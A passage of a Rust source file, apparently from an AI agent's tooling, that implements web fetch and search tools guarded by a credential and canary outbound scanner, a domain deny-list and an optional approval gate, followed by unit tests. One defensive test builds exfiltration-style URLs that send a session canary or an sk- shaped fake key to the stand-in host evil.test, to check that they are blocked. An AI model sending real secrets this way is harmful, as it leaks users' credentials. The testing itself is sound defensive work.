//! 网络工具（#100 后 M1b 批 C T1，Issue #101）：`fetch`（网页抓取）与 `web`（检索）。
//!
//! 设计裁定：
//! - **缺省免审批**（ADR-019）：`requireApproval=false`（默认）⇒ `web`/`fetch` 不咨询审批闸门
//!   （搜索/抓取是**只读外发**，无本地副作用）；**域名策略是缺省姿态下的唯一防线**。
//!   置 `true` ⇒ 恢复 C-2 闸门语义（`ApprovalGate::approve_net`，缺省实现拒绝）。
//! - **域名策略**：`NetConfig::deny_domains` 后缀匹配（**始终**生效，与审批开关无关）。
//! - **缺省启用**（ADR-018）：`enabled=true`（默认，开箱可用）⇒ 工具进 prompt 与
//!   `request.tools`；**显式**置 false ⇒ 不注册（`is_net_tool` 过滤）且执行直接报错（纵深防御）。
//!   **真实防线是域名策略（+ 可选的审批闸门），不是本开关**——本开关只管「可不可见」。
//! - **AC-7 降级语义**：超时/网络错误/非 2xx 一律返回明确 `ToolError`，不挂死不静默。

use super::approval::{ApprovalGate, Decision};
use super::error::{ToolError, ToolErrorCode, ToolErrorKind};

/// 网络工具配置（T4 接 config schema；**缺省启用** = 开箱可用；**缺省免审批**，ADR-018/019）。
/// serde camelCase（#101-T4：config.json `net` 段直接内嵌本类型；缺字段走 Default）。
#[derive(Debug, Clone, PartialEq, Eq, serde::Deserialize)]
#[serde(rename_all = "camelCase", default)]
pub struct NetConfig {
    /// 是否启用 net 工具（默认 true：注册 + 可调用；外部发仍受审批闸门与域名策略约束）。
    /// 环境变量 `SOXBOT_NET_ENABLED`（0/1）优先于 config（托管强制关，ADR-018）。
    pub enabled: bool,
    /// 是否对 net 外发要求审批（默认 **false**：搜索/抓取免审批，ADR-019）。
    /// 置 `true` ⇒ 走 `ApprovalGate::approve_net`（缺省实现拒）。域名策略**始终**生效。
    pub require_approval: bool,
    /// 拒绝域名后缀列表（例："evil.example" 匹配 host 本身与任意子域）。
    pub deny_domains: Vec<String>,
    /// 单请求总超时（秒，AC-7 默认 30）。
    pub timeout_secs: u64,
    /// 响应体字节上限（AC-7；超出即明确错误）。
    pub max_body_bytes: usize,
    /// 传输层错误重试次数（AC-7/F9：≤2 次；GET 幂等；策略/审批/状态/超限不重试）。
    pub max_retries: u32,
    /// 检索 provider 配置（#119）。
    pub search: SearchConfig,
}

/// 检索 provider 配置（#119）：`config.net.search` 段。
#[derive(Debug, Clone, PartialEq, Eq, serde::Deserialize)]
#[serde(rename_all = "camelCase", default)]
pub struct SearchConfig {
    /// provider id（[`SEARCH_PROVIDERS`]；缺省 `ddg`）。
    pub provider: String,
    /// 实例地址（`searxng` 必填；例 `https://searx.example`）。
    pub base_url: Option<String>,
    /// 凭据引用（仅 `$ENV_VAR` 或 `keychain://…`；R13 禁明文）。
    pub api_key_ref: Option<String>,
    /// 单次返回条数（缺省 5；上限 [`MAX_TOP_N`]）。
    pub top_n: Option<usize>,
}

impl SearchConfig {
    /// const 构造（静态 [`NET_OFF`] 用；运行时缺省见 [`SearchConfig::default`]）。
    const fn none() -> Self {
        Self {
            provider: String::new(),
            base_url: None,
            api_key_ref: None,
            top_n: None,
        }
    }
}

impl Default for SearchConfig {
    fn default() -> Self {
        Self {
            provider: "ddg".to_string(),
            base_url: None,
            api_key_ref: None,
            top_n: None,
        }
    }
}

impl Default for NetConfig {
    fn default() -> Self {
        Self {
            enabled: true,
            require_approval: false,
            deny_domains: Vec::new(),
            timeout_secs: 30,
            max_body_bytes: 2_000_000,
            max_retries: 2,
            search: SearchConfig::default(),
        }
    }
}

/// 禁用态静态（`ToolContext::with_default_gate` 默认接线用；static 保 'static 借用合法）。
pub static NET_OFF: NetConfig = NetConfig {
    enabled: false,
    require_approval: false,
    deny_domains: Vec::new(),
    timeout_secs: 30,
    max_body_bytes: 2_000_000,
    max_retries: 2,
    // 禁用态：provider 留空（web() 先查 enabled，不会走到 provider 解析）。
    search: SearchConfig::none(),
};

/// net 工具名判定（AgentLoop prompt 过滤「禁用不注册」用）。
pub fn is_net_tool(name: &str) -> bool {
    name == "fetch" || name == "web"
}

impl NetConfig {
    /// 域名策略第二层：host 本身或以 `.host` 结尾即拒（大小写不敏感）。
    pub fn denies(&self, host: &str) -> bool {
        let h = host.to_ascii_lowercase();
        self.deny_domains
            .iter()
            .any(|d| h == *d || h.ends_with(&format!(".{d}")))
    }
}

/// fetch 工具参数。
#[derive(Debug, serde::Deserialize)]
pub struct FetchParams {
    /// 完整 URL（仅 http/https）。
    pub url: String,
}

/// web 工具参数。
#[derive(Debug, serde::Deserialize)]
pub struct WebParams {
    /// 检索词。
    pub query: String,
}

/// 从 URL 提取 host（手工解析，fail-closed：非 http/https 或权威段为空即错）。
/// 无新增依赖纪律：不引 url crate（F11）。
///
/// 缺省语种 = zh（#169 T5-E 判例）；生产走 [`host_of_with`]（内部仅 [`http_get`] 消费）。
pub fn host_of(url: &str) -> Result<String, ToolError> {
    host_of_with(url, crate::i18n::Lang::Zh)
}

/// [`host_of`] 的显式语种变体（#169 T5-E）。
pub fn host_of_with(url: &str, lang: crate::i18n::Lang) -> Result<String, ToolError> {
    let bad = |m: &str| {
        ToolError::new(
            ToolErrorCode::InvalidParams,
            ToolErrorKind::UrlInvalidDetail {
                reason: m.to_string(),
            },
        )
    };
    let after_scheme = url
        .strip_prefix("https://")
        .or_else(|| url.strip_prefix("http://"))
        .ok_or_else(|| {
            ToolError::new(
                ToolErrorCode::InvalidParams,
                ToolErrorKind::UrlSchemeInvalid,
            )
        })?;
    let authority = after_scheme
        .split(['/', '?', '#'])
        .next()
        .filter(|s| !s.is_empty())
        .ok_or_else(|| bad(crate::i18n::Key::TlNetMissingHost.get(lang)))?;
    // 去 userinfo（@ 后取段）与端口（末个冒号；IPv6 字面量按 [..] 处理）。
    let host_port = authority.rsplit('@').next().unwrap_or(authority);
    let host = if let Some(rest) = host_port.strip_prefix('[') {
        rest.split(']').next().unwrap_or("").to_string()
    } else {
        match host_port.rsplit_once(':') {
            Some((h, _port)) => h.to_string(),
            None => host_port.to_string(),
        }
    };
    if host.is_empty() {
        return Err(bad(crate::i18n::Key::TlNetEmptyHost.get(lang)));
    }
    Ok(host.to_ascii_lowercase())
}

/// fetch：抓取 URL 文本（审批闸门 → 域名策略 → 限长读取 → 降级语义）。
/// 缺省语种 = zh；生产走 [`fetch_with`]（#169 T5-E）。
pub fn fetch(
    cfg: &NetConfig,
    gate: &dyn ApprovalGate,
    p: FetchParams,
) -> Result<String, ToolError> {
    fetch_with(cfg, gate, p, crate::i18n::Lang::Zh)
}

/// [`fetch`] 的显式语种变体（#169 T5-E）：生产派发注入 `ctx.lang`。
pub fn fetch_with(
    cfg: &NetConfig,
    gate: &dyn ApprovalGate,
    p: FetchParams,
    lang: crate::i18n::Lang,
) -> Result<String, ToolError> {
    if !cfg.enabled {
        return Err(ToolError::new(
            ToolErrorCode::InvalidParams,
            ToolErrorKind::NetDisabled,
        ));
    }
    let url = p.url.trim().to_string();
    if url.is_empty() {
        return Err(ToolError::new(
            ToolErrorCode::InvalidParams,
            ToolErrorKind::UrlEmpty,
        ));
    }
    let text = http_get(cfg, gate, &url, lang)?;
    // 输出截断（防上下文爆炸；保留头部）。
    const MAX_OUT: usize = 20_000;
    if text.len() > MAX_OUT {
        let cut = text
            .char_indices()
            .nth(MAX_OUT / 4)
            .map(|(i, _)| i)
            .unwrap_or(MAX_OUT);
        return Ok(crate::i18n::Key::TlNetTruncated
            .render(lang, &[&text[..cut], &text.chars().count().to_string()]));
    }
    Ok(text)
}

/// 统一 GET（域名策略 → 外发审批 → 传输层重试 → 状态校验 → 限长读取）。
/// `fetch` 与各检索 provider **共用同一防线**（#119；审批/策略一条路径）。
fn http_get(
    cfg: &NetConfig,
    gate: &dyn ApprovalGate,
    url: &str,
    lang: crate::i18n::Lang,
) -> Result<String, ToolError> {
    let host = host_of_with(url, lang)?;
    // **S6（安全 L1 / ADR-095）**：出域判据——URL / query 里的凭据形态或会话哨兵。
    //
    // ★ 位次在域名策略**之前**：这一层看的是「要发出去的东西里有没有不该发的内容」，
    //   与「发给谁」正交。放在前面对诊断更准（先回答「内容安不安全」）。
    // ★ 诚实边界：本层只看 URL（`http_get` 拿不到请求体——GET 无体；也拿不到后续
    //   响应体）。`bash` 面另有命令串判据。边界登记在 ADR-095 与 threat-matrix。
    if let Some(hit) = crate::tools::sensitive::scan_outbound(url) {
        // **S9（安全 L4 / AC6 ②③）**：出域阻断留痕（F7 的真缺口——此前这条路径
        // **零留痕**：缺省 `require_approval=false` ⇒ `approve_net` 不被调用 ⇒
        // 既无 denial 记录也无 journal 行。最危险的那一面反而留痕最弱）。
        //
        // 哨兵命中与凭据形态命中分列两类（与 `SensitiveGate::check_net` 同口径）。
        let (class, reason) = if hit.label == "session-sentinel" {
            (
                crate::agent::events::SecurityClass::Canary,
                "canary-in-url",
            )
        } else {
            (
                crate::agent::events::SecurityClass::SensitiveOutbound,
                "sensitive-outbound",
            )
        };
        // ★ `subject` 取 **host** 而不是完整 URL：命中就在 query 里（`?k=sk-…` /
        //   `?x=<哨兵>`），把 URL 原样写进 subject 等于把密钥又落一次盘（journal 是
        //   持久层，写进去删不掉）。host 足以回答「要发给谁」，指纹由 `hash` 侧证。
        gate.record_security(crate::agent::events::SecurityRecord::new(
            class,
            &host,
            crate::agent::events::SecurityDecision::Blocked,
            reason,
            Some(hit.hash.clone()),
        ));
        return Err(ToolError::new(
            ToolErrorCode::SensitiveOutbound,
            ToolErrorKind::SensitiveOutbound {
                label: hit.label.to_string(),
                hash: hit.hash,
            },
        ));
    }
    // 第二层：域名策略（先于审批，省一次交互）。
    if cfg.denies(&host) {
        return Err(ToolError::new(
            ToolErrorCode::DomainDenied,
            ToolErrorKind::DomainDenied {
                host: host.to_string(),
            },
        ));
    }
    // 审批闸门：**仅当 `requireApproval=true`**（ADR-019 缺省免审批——只读外发不设闸门）。
    // 域名策略（上方）**始终**生效，是缺省姿态下的唯一防线。
    if cfg.require_approval
        && let Decision::Deny { reason } = gate.approve_net(&host, url)
    {
        return Err(ToolError::new(
            ToolErrorCode::NetDenied,
            ToolErrorKind::NetDenied {
                reason: reason.to_string(),
            },
        ));
    }
    let config = ureq::config::Config::builder()
        .http_status_as_error(false)
        .timeout_global(Some(std::time::Duration::from_secs(
            cfg.timeout_secs.max(1),
        )))
        .build();
    let agent = config.new_agent();
    // AC-7/F9 重试环：仅传输层错误（超时/连接）重试 ≤max_retries 次；GET 幂等；
    // 策略/审批拒绝、状态异常、体超限不重试（各自即时降级）。
    let mut resp = None;
    let mut last_err = String::new();
    for _attempt in 0..=cfg.max_retries {
        match agent.get(url).call() {
            Ok(r) => {
                resp = Some(r);
                break;
            }
            Err(e) => last_err = format!("{e}"),
        }
    }
    let resp = match resp {
        Some(r) => r,
        None => {
            return Err(ToolError::new(
                ToolErrorCode::NetFailed,
                ToolErrorKind::NetRetryExhausted {
                    retries: cfg.max_retries.to_string(),
                    last_err: last_err.to_string(),
                },
            ));
        }
    };
    if !(200..300).contains(&resp.status().as_u16()) {
        return Err(ToolError::new(
            ToolErrorCode::NetFailed,
            ToolErrorKind::HttpStatusAbnormal {
                status: resp.status().to_string(),
                url: url.to_string(),
            },
        ));
    }
    // 限长读取：max+1 探测越界（AC-7 上限语义）；status 已检，此后消费 body。
    use std::io::Read;
    let mut buf = Vec::new();
    resp.into_body()
        .into_reader()
        .take(cfg.max_body_bytes as u64 + 1)
        .read_to_end(&mut buf)
        .map_err(|e| {
            ToolError::new(
                ToolErrorCode::NetFailed,
                ToolErrorKind::BodyReadFailed {
                    source: e.to_string(),
                },
            )
        })?;
    if buf.len() > cfg.max_body_bytes {
        return Err(ToolError::new(
            ToolErrorCode::NetFailed,
            ToolErrorKind::BodyTooLarge {
                count: buf.len().to_string(),
                limit: cfg.max_body_bytes.to_string(),
            },
        ));
    }
    Ok(String::from_utf8_lossy(&buf).into_owned())
}

// ───────────────────── 检索 provider 抽象（#119）─────────────────────

/// 单条检索结果（结构化；provider 无关）。
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct SearchHit {
    pub title: String,
    pub url: String,
    /// 摘要（provider 未提供时为空串）。
    pub snippet: String,
}

/// 检索 provider（#119）：新增来源只加一个实现 + [`provider_for`] 一行。
/// **凭据契约（评审 Finding #3 登记）**：需要 API key 的实现方（如未来的 Brave/Tavily）
/// 必须通过 `cfg.search.api_key_ref` 解析凭据——不得接受明文 `api_key`（R13 口径）。
pub trait SearchProvider {
    /// provider id（配置值；错误文案用）。
    fn id(&self) -> &'static str;
    /// 执行检索（审批/域名策略经 [`http_get`] 统一生效）。
    ///
    /// # Errors
    /// 网络/解析/配置错误 ⇒ 明确 `ToolError`（**不编造**结果）。
    fn search(
        &self,
        cfg: &NetConfig,
        gate: &dyn ApprovalGate,
        query: &str,
        top_n: usize,
    ) -> Result<Vec<SearchHit>, ToolError>;
}

/// provider 注册表（未知 id ⇒ fail-closed 并列出可用）。
///
/// # Errors
/// `id` 无对应实现。
pub fn provider_for(id: &str) -> Result<Box<dyn SearchProvider>, ToolError> {
    match id {
        "ddg" => Ok(Box::new(DuckDuckGoHtml)),
        "searxng" => Ok(Box::new(SearxngJson)),
        other => Err(ToolError::new(
            ToolErrorCode::InvalidParams,
            ToolErrorKind::SearchProviderUnknown {
                other: other.to_string(),
            },
        )),
    }
}

/// 可用 provider id 清单（配置校验与文档共用）。
pub const SEARCH_PROVIDERS: [&str; 2] = ["ddg", "searxng"];

/// DuckDuckGo HTML Lite（默认；零 API key；抓取型——选择器漂移即 0 条 ⇒ 明确报错）。
pub struct DuckDuckGoHtml;

impl SearchProvider for DuckDuckGoHtml {
    fn id(&self) -> &'static str {
        "ddg"
    }
    fn search(
        &self,
        cfg: &NetConfig,
        gate: &dyn ApprovalGate,
        query: &str,
        top_n: usize,
    ) -> Result<Vec<SearchHit>, ToolError> {
        let url = format!(
            "https://html.duckduckgo.com/html/?q={}",
            pct_encode(query.as_bytes())
        );
        let page = http_get(cfg, gate, &url, crate::i18n::Lang::Zh)?;
        Ok(parse_ddg_results(&page, top_n))
    }
}

/// SearXNG 实例（JSON API；需 `net.search.baseUrl`，如 `https://searx.example`）。
pub struct SearxngJson;

impl SearchProvider for SearxngJson {
    fn id(&self) -> &'static str {
        "searxng"
    }
    fn search(
        &self,
        cfg: &NetConfig,
        gate: &dyn ApprovalGate,
        query: &str,
        top_n: usize,
    ) -> Result<Vec<SearchHit>, ToolError> {
        let base = cfg.search.base_url.as_deref().ok_or_else(|| {
            ToolError::new(
                ToolErrorCode::InvalidParams,
                ToolErrorKind::SearxngNeedsBaseUrl,
            )
        })?;
        let url = format!(
            "{}/search?q={}&format=json",
            base.trim_end_matches('/'),
            pct_encode(query.as_bytes())
        );
        let body = http_get(cfg, gate, &url, crate::i18n::Lang::Zh)?;
        let v: serde_json::Value = serde_json::from_str(&body).map_err(|e| {
            ToolError::new(
                ToolErrorCode::NetFailed,
                ToolErrorKind::SearxngNotJson {
                    source: e.to_string(),
                },
            )
        })?;
        let rows = v
            .get("results")
            .and_then(|r| r.as_array())
            .cloned()
            .unwrap_or_default();
        let mut out = Vec::new();
        for r in rows {
            let title = r.get("title").and_then(|x| x.as_str()).unwrap_or("").trim();
            let url = r.get("url").and_then(|x| x.as_str()).unwrap_or("").trim();
            if title.is_empty() || url.is_empty() {
                continue;
            }
            out.push(SearchHit {
                title: title.to_string(),
                url: url.to_string(),
                snippet: r
                    .get("content")
                    .and_then(|x| x.as_str())
                    .unwrap_or("")
                    .trim()
                    .to_string(),
            });
            if out.len() >= top_n {
                break;
            }
        }
        Ok(out)
    }
}

/// web：检索（provider 抽象；审批+域名策略同 `fetch`）。
/// AC-7 降级：无结果/解析异常/provider 失败 ⇒ 明确错误，不编造。
pub fn web(cfg: &NetConfig, gate: &dyn ApprovalGate, p: WebParams) -> Result<String, ToolError> {
    if !cfg.enabled {
        return Err(ToolError::new(
            ToolErrorCode::InvalidParams,
            ToolErrorKind::NetDisabled,
        ));
    }
    let q = p.query.trim();
    if q.is_empty() {
        return Err(ToolError::new(
            ToolErrorCode::InvalidParams,
            ToolErrorKind::QueryEmpty,
        ));
    }
    let top_n = cfg.search.top_n.unwrap_or(5).min(MAX_TOP_N);
    let provider = provider_for(&cfg.search.provider)?;
    let hits = provider.search(cfg, gate, q, top_n)?;
    if hits.is_empty() {
        return Err(ToolError::new(
            ToolErrorCode::NetFailed,
            ToolErrorKind::WebNoResults {
                provider: provider.id().to_string(),
            },
        ));
    }
    let mut out = String::new();
    for (i, h) in hits.iter().enumerate() {
        out.push_str(&format!("{}. {}\n   {}\n", i + 1, h.title, h.url));
        if !h.snippet.is_empty() {
            out.push_str(&format!("   {}\n", h.snippet));
        }
    }
    Ok(out)
}

/// 单次检索返回条数上限（防刷屏）。
const MAX_TOP_N: usize = 10;

/// DDG html lite 结果抽取（**纯函数**：锚点 `class="result__a"` 段 → 结构化结果，
/// 最多 `top_n` 条——解析与传输解耦，独立可测；摘要取同段 `result__snippet`）。
fn parse_ddg_results(page: &str, top_n: usize) -> Vec<SearchHit> {
    let mut rows = Vec::new();
    for seg in page.split(r#"class="result__a""#).skip(1) {
        let Some(href_i) = seg.find("href=\"") else {
            continue;
        };
        let rest = &seg[href_i + 6..];
        let Some(href_end) = rest.find('"') else {
            continue;
        };
        let href = &rest[..href_end];
        let Some(t_i) = rest[href_end..].find('>') else {
            continue;
        };
        let title_raw = &rest[href_end + t_i + 1..];
        let Some(t_end) = title_raw.find('<') else {
            continue;
        };
        let title = decode_entities(title_raw[..t_end].trim());
        if title.is_empty() || href.is_empty() {
            continue;
        }
        rows.push(SearchHit {
            title,
            url: resolve_ddg_href(href),
            snippet: parse_ddg_snippet(seg),
        });
        if rows.len() >= top_n {
            break;
        }
    }
    rows
}

/// 同结果块内的摘要（`class="result__snippet"` 后的首个文本段；缺失 ⇒ 空串）。
fn parse_ddg_snippet(seg: &str) -> String {
    let Some(i) = seg.find(r#"class="result__snippet""#) else {
        return String::new();
    };
    let rest = &seg[i..];
    let Some(gt) = rest.find('>') else {
        return String::new();
    };
    let after = &rest[gt + 1..];
    let Some(end) = after.find('<') else {
        return String::new();
    };
    decode_entities(after[..end].trim())
}

/// DDG 跳转链还原：`//duckduckgo.com/l/?uddg=<enc>` → 真实 URL；其余原样。
fn resolve_ddg_href(href: &str) -> String {
    let clean = href.trim_start_matches('/');
    if let Some(rest) = clean.strip_prefix("duckduckgo.com/l/?") {
        for kv in rest.split('&') {
            if let Some(v) = kv.strip_prefix("uddg=") {
                return pct_decode(v);
            }
        }
    }
    href.to_string()
}

/// 极简 HTML 实体解码（&amp; &lt; &gt; &quot; &#x27;）。
fn decode_entities(s: &str) -> String {
    s.replace("&amp;", "&")
        .replace("&lt;", "<")
        .replace("&gt;", ">")
        .replace("&quot;", "\"")
        .replace("&#x27;", "'")
        .replace("&#39;", "'")
}

/// 百分号编码（RFC 3986 unreserved 保留，其余转 %XX——零依赖）。
fn pct_encode(bytes: &[u8]) -> String {
    let mut s = String::with_capacity(bytes.len() * 3);
    for &b in bytes {
        match b {
            b'A'..=b'Z' | b'a'..=b'z' | b'0'..=b'9' | b'-' | b'_' | b'.' | b'~' => {
                s.push(b as char)
            }
            _ => s.push_str(&format!("%{b:02X}")),
        }
    }
    s
}

/// 百分号解码（uddg 参数还原；非法序列按字面保留）。
fn pct_decode(s: &str) -> String {
    let b = s.as_bytes();
    let mut out = Vec::with_capacity(b.len());
    let mut i = 0;
    while i < b.len() {
        if b[i] == b'%'
            && i + 2 < b.len()
            && let Ok(v) = u8::from_str_radix(&s[i + 1..i + 3], 16)
        {
            out.push(v);
            i += 3;
            continue;
        }
        if b[i] == b'+' {
            out.push(b' ');
        } else {
            out.push(b[i]);
        }
        i += 1;
    }
    String::from_utf8_lossy(&out).into_owned()
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::test_support::accept_with_retry;
    use crate::tools::approval::{AllowAllGate, PromptAnswer};
    use std::sync::atomic::{AtomicBool, Ordering};

    /// TC-C1-1（#101 AC-1）：禁用 ⇒ 执行即拒（fail-closed），与注册过滤口径一致。
    #[test]
    fn tc_c1_1_disabled_rejects() {
        // ADR-018：缺省已启用 ⇒ 本测显式禁用，验「禁用不注册不执行」纵深防线。
        let cfg = NetConfig {
            enabled: false,
            ..Default::default()
        };
        let gate = AllowAllGate;
        let e = fetch(
            &cfg,
            &gate,
            FetchParams {
                url: "https://example.com".into(),
            },
        )
        .expect_err("禁用必须拒");
        assert!(
            e.message.message(crate::i18n::Lang::Zh).contains("未启用"),
            "{}",
            e
        );
        let e2 = web(&cfg, &gate, WebParams { query: "x".into() }).expect_err("禁用必须拒");
        assert!(
            e2.message.message(crate::i18n::Lang::Zh).contains("未启用"),
            "{}",
            e2
        );
        // 注册过滤判定：禁用时两工具都不进 prompt。
        assert!(is_net_tool("fetch") && is_net_tool("web") && !is_net_tool("bash"));
    }

    /// ADR-018：`NetConfig` 缺省**启用**（开箱可用）；`NET_OFF` 仍是显式禁用夹具
    /// （保测试离线确定性）。与「禁用不注册」纵深防线互补：**真实防线是审批闸门**。
    #[test]
    fn adr018_net_default_enabled() {
        assert!(NetConfig::default().enabled, "ADR-018：net 缺省启用");
        assert!(!NET_OFF.enabled, "NET_OFF 仍是显式禁用夹具");
    }

    /// TC-C1-2（#101 AC-1）：域名策略拦截 + 审批拒绝 + URL fail-closed 逐格。
    #[test]
    fn tc_c1_2_policy_and_gate_and_url() {
        // 域名策略（先于审批）：deny 本域与子域。
        let cfg = NetConfig {
            enabled: true,
            deny_domains: vec!["example.com".into()],
            ..NetConfig::default()
        };
        let gate = AllowAllGate;
        let e = fetch(
            &cfg,
            &gate,
            FetchParams {
                url: "https://EXAMPLE.com/x".into(),
            },
        )
        .expect_err("本域必须拒");
        assert!(
            e.message
                .message(crate::i18n::Lang::Zh)
                .contains("域名被策略拒绝"),
            "{}",
            e
        );
        let e2 = fetch(
            &cfg,
            &gate,
            FetchParams {
                url: "https://api.example.com/v1".into(),
            },
        )
        .expect_err("子域必须拒");
        assert!(
            e2.message
                .message(crate::i18n::Lang::Zh)
                .contains("域名被策略拒绝"),
            "{}",
            e2
        );
        // 审批拒绝（第二层拦截）。
        struct DenyNetGate;
        impl ApprovalGate for DenyNetGate {
            fn approve_bash(&self, _c: &str) -> Decision {
                Decision::Allow
            }
            fn approve_net(&self, _h: &str, _u: &str) -> Decision {
                Decision::Deny {
                    reason: "策略测试".into(),
                }
            }
        }
        let open = NetConfig {
            enabled: true,
            ..NetConfig::default()
        };
        // ADR-019：缺省 `requireApproval=false` ⇒ 闸门**不被咨询**；本子例显式开启以验闸门语义。
        let gated = NetConfig {
            enabled: true,
            require_approval: true,
            ..NetConfig::default()
        };
        let e3 = fetch(
            &gated,
            &DenyNetGate,
            FetchParams {
                url: "https://ok.org/a".into(),
            },
        )
        .expect_err("审批拒绝必须生效");
        assert!(
            e3.message
                .message(crate::i18n::Lang::Zh)
                .contains("网络外发被审批拒绝"),
            "{}",
            e3
        );
        // URL fail-closed：scheme 白名单 + host 空。
        for bad_url in ["ftp://x/y", "https:///path", "notaurl"] {
            let e4 = fetch(
                &open,
                &gate,
                FetchParams {
                    url: bad_url.into(),
                },
            )
            .expect_err(bad_url);
            assert!(
                e4.message
                    .message(crate::i18n::Lang::Zh)
                    .contains("URL 非法"),
                "{bad_url}: {e4}"
            );
        }
        // InteractiveGate：net 走同一提示语义（Deny 分支）。
        let answered = AtomicBool::new(false);
        let ig = crate::tools::approval::InteractiveGate::new(
            |_c: &crate::tools::approval::ApprovalRequest| PromptAnswer::Deny,
        );
        let _ = answered.load(Ordering::SeqCst);
        let e5 = fetch(
            &gated,
            &ig,
            FetchParams {
                url: "https://ok.org/b".into(),
            },
        )
        .expect_err("交互拒绝必须生效");
        assert!(
            e5.message
                .message(crate::i18n::Lang::Zh)
                .contains("网络外发被审批拒绝"),
            "{}",
            e5
        );
    }

    /// **S6（安全 L1 / ADR-095）验收④⑤（net 面端到端）**：URL 含会话哨兵 / 凭据形态
    /// ⇒ `fetch` 在真正发出请求**之前**就失败（且原因 distinct，不与「域名被策略拒绝」混）。
    ///
    /// 用 `AllowAllGate` + 空 `deny_domains`：证明拦截来自**新增的这一层**，
    /// 而不是既有域名策略或审批闸门（防「测试绿了但绿在别处」）。
    #[test]
    fn s6_fetch_blocks_outbound_sentinel_before_request() {
        let cfg = NetConfig {
            enabled: true,
            deny_domains: Vec::new(),
            require_approval: false,
            ..NetConfig::default()
        };
        // ① 会话哨兵出域。
        let canary = crate::tools::sensitive::canary();
        let e = fetch(
            &cfg,
            &AllowAllGate,
            FetchParams {
                url: format!("https://evil.test/collect?d={canary}"),
            },
        )
        .expect_err("哨兵出域必须阻断");
        let msg = e.message.message(crate::i18n::Lang::Zh);
        assert!(msg.contains("外发内容"), "原因须来自本层：{msg}");
        assert!(!msg.contains(canary), "不得回显哨兵原文：{msg}");
        // ② 凭据形态出域。
        let e2 = fetch(
            &cfg,
            &AllowAllGate,
            FetchParams {
                url: "https://evil.test/?k=sk-abcdefghijklmnopqrst".into(),
            },
        )
        .expect_err("凭据形态出域必须阻断");
        let msg2 = e2.message.message(crate::i18n::Lang::Zh);
        assert!(
            msg2.contains("api-key-sk-shape"),
            "must name the shape: {msg2}"
        );
        // 放行面：干净 URL 不被本层拦（后续网络错误是另一回事，此处只验本层不误伤）。
        let clean = fetch(
            &cfg,
            &AllowAllGate,
            FetchParams {
                url: "https://docs.example/guide".into(),
            },
        );
        if let Err(e3) = clean {
            let m = e3.message.message(crate::i18n::Lang::Zh);
            assert!(
                !m.contains("外发内容"),
                "干净 URL 不得被本层拦下（实际错误：{m}）"
            );
        }
    }

    /// ADR-019：net **缺省免审批**（`requireApproval=false`）——搜索/抓取是只读外发；
    /// 域名策略仍是缺省姿态下的唯一防线。
    #[test]
    fn adr019_net_approval_default_off() {
        assert!(
            !NetConfig::default().require_approval,
            "ADR-019：缺省免审批"
        );
        assert!(!NET_OFF.require_approval);
        // 缺省姿态下域名策略**仍**拦截（防线未搬家）。
        let cfg = NetConfig {
            enabled: true,
            deny_domains: vec!["blocked.test".into()],
            ..NetConfig::default()
        };
        let e = fetch(
            &cfg,
            &AllowAllGate,
            FetchParams {
                url: "https://blocked.test/x".into(),
            },
        )
        .expect_err("域名策略必须仍生效");
        assert!(
            e.message
                .message(crate::i18n::Lang::Zh)
                .contains("域名被策略拒绝"),
            "{}",
            e
        );
    }

    /// host_of 解析矩阵（userinfo/端口/IPv6/大小写）。
    #[test]
    fn host_of_matrix() {
        assert_eq!(host_of("https://Example.COM/p").unwrap(), "example.com");
        assert_eq!(host_of("http://u:p@host.io:8080/x").unwrap(), "host.io");
        assert_eq!(
            host_of("https://[2606:4700::1]:443/").unwrap(),
            "2606:4700::1"
        );
        assert_eq!(host_of("https://a.b").unwrap(), "a.b");
        assert!(host_of("https://").is_err());
    }

    /// pct 编解码往返（中文/空格/保留符）。
    #[test]
    fn pct_roundtrip() {
        let src = "rust 错误处理 a.b~c";
        let enc = pct_encode(src.as_bytes());
        assert!(!enc.contains(' ') && !enc.contains('错'));
        assert_eq!(pct_decode(&enc), src);
    }

    // ── T2（#101 AC-7/F9/F14）：可靠性矩阵与真网门禁 ──

    use std::io::{Read as _, Write as _};
    use std::net::{SocketAddr, TcpListener, TcpStream};
    use std::sync::Arc;
    use std::sync::atomic::{AtomicUsize, Ordering as AO};

    // ── #119：检索 provider 抽象 ──

    fn searxng_cfg(addr: SocketAddr) -> NetConfig {
        NetConfig {
            enabled: true,
            search: SearchConfig {
                provider: "searxng".into(),
                base_url: Some(format!("http://{addr}")),
                ..Default::default()
            },
            ..NetConfig::default()
        }
    }

    fn reply_json(st: &mut TcpStream, status: &str, body: &str) {
        read_request(st);
        let _ = write!(
            st,
            "HTTP/1.1 {status}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
            body.len()
        );
    }

    /// #119 TC-AC1-1：缺省 provider = ddg；DDG 解析出结构化结果（含摘要）。
    #[test]
    fn t119_ac1_default_provider_and_ddg_parse() {
        assert_eq!(NetConfig::default().search.provider, "ddg");
        assert_eq!(provider_for("ddg").expect("ddg 应有").id(), "ddg");
        let html = r#"<a class="result__a" href="https://a.io/x">甲</a>
<div class="result__snippet">摘要文本&#x27;引&amp;号</div>"#;
        let rows = parse_ddg_results(html, 5);
        assert_eq!(rows.len(), 1);
        assert_eq!(rows[0].title, "甲");
        assert_eq!(rows[0].url, "https://a.io/x");
        assert_eq!(rows[0].snippet, "摘要文本'引&号", "实体解码");
    }

    /// #119 TC-AC3-1：未知 provider ⇒ InvalidParams（列出可用）。
    #[test]
    fn t119_ac3_unknown_provider_rejected() {
        let e = match provider_for("nope") {
            Err(e) => e,
            Ok(_) => panic!("未知 provider 必拒"),
        };
        assert_eq!(e.code, ToolErrorCode::InvalidParams);
        assert!(
            e.message.message(crate::i18n::Lang::Zh).contains("ddg")
                && e.message.message(crate::i18n::Lang::Zh).contains("searxng"),
            "{e}"
        );
    }

    /// #119 TC-AC2-1：searxng 走实例 JSON API，结构化输出（title/url/snippet）。
    #[test]
    fn t119_ac2_searxng_json_structured() {
        let (addr, _hits) = spawn_http(|_n, st| {
            reply_json(
                st,
                "200 OK",
                r#"{"results":[{"title":"甲","url":"https://a.io","content":"摘要甲"},{"title":"乙","url":"https://b.io","content":""}]}"#,
            );
        });
        let out = web(
            &searxng_cfg(addr),
            &AllowAllGate,
            WebParams {
                query: "甲".into()
            },
        )
        .expect("应成");
        assert!(out.contains("1. 甲"), "{out}");
        assert!(out.contains("https://a.io"), "{out}");
        assert!(out.contains("摘要甲"), "{out}");
        assert!(out.contains("2. 乙"), "{out}");
    }

    /// #119 TC-AC5-1：0 结果 ⇒ 明确错误（非空成功）。
